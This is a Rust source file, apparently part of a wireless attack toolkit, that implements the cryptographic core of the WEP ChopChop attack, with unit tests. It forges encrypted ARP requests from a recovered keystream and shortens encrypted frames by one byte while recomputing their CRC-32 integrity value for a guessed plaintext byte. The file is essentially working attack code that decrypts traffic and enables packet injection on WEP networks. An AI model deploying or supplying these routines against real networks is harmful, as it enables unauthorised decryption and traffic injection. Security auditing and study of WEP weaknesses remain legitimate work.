//! Pure WEP crypto for ChopChop (`dot11.wep.crypto`).

use wifit3_crypto::{crc_register, crc32, reverse_crc_byte};

use crate::error::{ProtocolError, Result};

const SNAP_ARP: [u8; 8] = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06];
const ARP_HDR: [u8; 8] = [0x00, 0x01, 0x08, 0x00, 0x06, 0x04, 0x00, 0x01];

/// CRC-32 residue of any `data ++ icv(data)` blob.
pub const CRC32_RESIDUE: u32 = 0x2144_df1c;

/// 4-byte WEP ICV: CRC-32 of `plaintext`, little-endian.
pub fn icv(plaintext: &[u8]) -> [u8; 4] {
    crc32(plaintext).to_le_bytes()
}

/// XOR `plaintext ++ icv(plaintext)` with a recovered keystream.
pub fn wep_encrypt(keystream: &[u8], plaintext: &[u8]) -> Result<Vec<u8>> {
    let mut blob = plaintext.to_vec();
    blob.extend_from_slice(&icv(plaintext));
    if keystream.len() < blob.len() {
        return Err(ProtocolError::KeystreamTooShort { need: blob.len(), have: keystream.len() });
    }
    Ok(blob.iter().zip(keystream.iter()).map(|(b, k)| b ^ k).collect())
}

/// The 36-byte cleartext of a broadcast ARP request (LLC/SNAP ++ ARP).
pub fn arp_request_plaintext(
    sender_mac: &[u8],
    sender_ip: &[u8],
    target_ip: &[u8],
) -> Result<Vec<u8>> {
    if sender_mac.len() != 6 || sender_ip.len() != 4 || target_ip.len() != 4 {
        return Err(ProtocolError::InvalidArpFields);
    }
    let mut out = Vec::with_capacity(36);
    out.extend_from_slice(&SNAP_ARP);
    out.extend_from_slice(&ARP_HDR);
    out.extend_from_slice(sender_mac);
    out.extend_from_slice(sender_ip);
    out.extend_from_slice(&[0u8; 6]);
    out.extend_from_slice(target_ip);
    Ok(out)
}

/// Forge a broadcast ARP-request encrypted body from recovered keystream.
pub fn forge_arp_request(
    keystream: &[u8],
    sender_mac: &[u8],
    sender_ip: &[u8],
    target_ip: &[u8],
) -> Result<Vec<u8>> {
    let plaintext = arp_request_plaintext(sender_mac, sender_ip, target_ip)?;
    wep_encrypt(keystream, &plaintext)
}

fn gf2_solve(cols: &[u32], y: u32) -> Option<u32> {
    let mut pivots: [Option<(u32, u32)>; 32] = [None; 32];
    for (i, &col) in cols.iter().enumerate() {
        let mut v = col;
        let mut tag = 1u32 << i;
        for bit in (0..32).rev() {
            if v >> bit & 1 == 0 {
                continue;
            }
            if let Some((pv, pt)) = pivots[bit] {
                v ^= pv;
                tag ^= pt;
            } else {
                pivots[bit] = Some((v, tag));
                break;
            }
        }
    }
    let mut x = 0u32;
    let mut yv = y;
    for bit in (0..32).rev() {
        if yv >> bit & 1 == 0 {
            continue;
        }
        let (pv, pt) = pivots[bit]?;
        yv ^= pv;
        x ^= pt;
    }
    Some(x)
}

fn patch_zeros(zlen: usize, target_crc: u32) -> Option<[u8; 4]> {
    let mut zeros = vec![0u8; zlen + 4];
    let base = crc32(&zeros);
    let mut cols = [0u32; 32];
    for (i, col) in cols.iter_mut().enumerate() {
        zeros[zlen..].copy_from_slice(&(1u32 << i).to_le_bytes());
        *col = crc32(&zeros) ^ base;
    }
    let x = gf2_solve(&cols, target_crc ^ base)?;
    Some(x.to_le_bytes())
}

/// ChopChop core: shorten an encrypted body and repatch its ICV for `plaintext_guess`.
pub fn chop_last_byte_and_fixup(body: &[u8], plaintext_guess: u8) -> Result<Vec<u8>> {
    if body.len() < 5 {
        return Err(ProtocolError::BodyTooShortToChop);
    }
    let n1 = body.len() - 1;
    let reg_p = CRC32_RESIDUE ^ 0xffff_ffff;
    let reg_pchop = reverse_crc_byte(reg_p, plaintext_guess);
    let crc_pchop = reg_pchop ^ 0xffff_ffff;
    let zeros = vec![0u8; n1];
    let target = CRC32_RESIDUE ^ crc_pchop ^ crc32(&zeros);
    let corr = patch_zeros(n1 - 4, target).ok_or(ProtocolError::CrcSolveFailed)?;
    let mut out = body[..n1].to_vec();
    for i in 0..4 {
        out[n1 - 4 + i] ^= corr[i];
    }
    Ok(out)
}

#[allow(dead_code)]
fn crc_raw(data: &[u8]) -> u32 {
    crc_register(data, 0xffff_ffff) ^ 0xffff_ffff
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn wep_icv_and_keystream_roundtrip() {
        assert_eq!(icv(b"abc"), crc32(b"abc").to_le_bytes());
        let ks: Vec<u8> = (0..64u8).collect();
        let pt = b"hello world";
        let body = wep_encrypt(&ks, pt).expect("encrypt");
        let dec: Vec<u8> = body.iter().zip(ks.iter()).map(|(b, k)| b ^ k).collect();
        assert_eq!(&dec[..pt.len()], pt);
        assert_eq!(&dec[pt.len()..], &icv(pt));
        assert_eq!(
            wep_encrypt(&[0u8; 4], b"too long for this keystream"),
            Err(ProtocolError::KeystreamTooShort { need: 31, have: 4 })
        );
    }

    #[test]
    fn forged_arp_request_is_valid() {
        let ks: Vec<u8> = (0..64).map(|i| (i * 7 + 3) as u8).collect();
        let sender_mac = [0x02, 0, 0, 0, 0, 1];
        let sender_ip = [192, 168, 1, 123];
        let target_ip = [192, 168, 1, 1];
        let body = forge_arp_request(&ks, &sender_mac, &sender_ip, &target_ip).expect("forge");
        let pt: Vec<u8> = body.iter().zip(ks.iter()).map(|(b, k)| b ^ k).collect();
        let msg = &pt[..36];
        assert_eq!(&msg[..8], &SNAP_ARP);
        assert_eq!(&msg[8..16], &ARP_HDR);
        assert_eq!(&msg[16..22], &sender_mac);
        assert_eq!(&msg[22..32], &[192, 168, 1, 123, 0, 0, 0, 0, 0, 0]);
        assert_eq!(&msg[32..36], &target_ip);
        assert_eq!(&pt[36..], &icv(msg));
        assert_eq!(
            forge_arp_request(&[0u8; 20], &sender_mac, &sender_ip, &target_ip),
            Err(ProtocolError::KeystreamTooShort { need: 40, have: 20 })
        );
        assert_eq!(
            forge_arp_request(&ks, &[0; 5], &sender_ip, &target_ip),
            Err(ProtocolError::InvalidArpFields)
        );
    }

    #[test]
    fn chop_fixup_valid_for_correct_guess_only() {
        let mut state = 7u32;
        for _ in 0..20 {
            let mut ks = [0u8; 80];
            for slot in &mut ks {
                state = state.wrapping_mul(1103515245).wrapping_add(12345);
                *slot = (state >> 16) as u8;
            }
            let len = 8 + (state as usize % 32);
            let mut data = vec![0u8; len];
            for slot in &mut data {
                state = state.wrapping_mul(1103515245).wrapping_add(12345);
                *slot = (state >> 16) as u8;
            }
            let body = wep_encrypt(&ks, &data).expect("body");
            let plaintext = [data.as_slice(), &icv(&data)].concat();
            let true_last = *plaintext.last().expect("last");
            let short = chop_last_byte_and_fixup(&body, true_last).expect("chop");
            let p_short: Vec<u8> = short.iter().zip(ks.iter()).map(|(b, k)| b ^ k).collect();
            assert_eq!(crc32(&p_short), CRC32_RESIDUE);
            let wrong = chop_last_byte_and_fixup(&body, true_last ^ 0x5a).expect("chop");
            let p_wrong: Vec<u8> = wrong.iter().zip(ks.iter()).map(|(b, k)| b ^ k).collect();
            assert_ne!(crc32(&p_wrong), CRC32_RESIDUE);
        }
        assert_eq!(chop_last_byte_and_fixup(&[0; 4], 0), Err(ProtocolError::BodyTooShortToChop));
    }

    #[test]
    fn crc_raw_matches_crc32() {
        assert_eq!(crc_raw(b"hello world"), crc32(b"hello world"));
    }

    #[test]
    fn patch_zeros_hits_random_targets() {
        let mut state = 0x517c_c1b7_2722_0a95u64;
        let mut next_byte = || {
            state ^= state >> 12;
            state ^= state << 25;
            state ^= state >> 27;
            (state.wrapping_mul(0x2545_f491_4f6c_dd1d) & 0xff) as u8
        };
        for _ in 0..50 {
            let zlen = (next_byte() % 40) as usize;
            let corr = [next_byte(), next_byte(), next_byte(), next_byte()];
            let mut blob = vec![0u8; zlen];
            blob.extend_from_slice(&corr);
            let target = crc32(&blob);
            assert_eq!(patch_zeros(zlen, target), Some(corr));
        }
    }
}
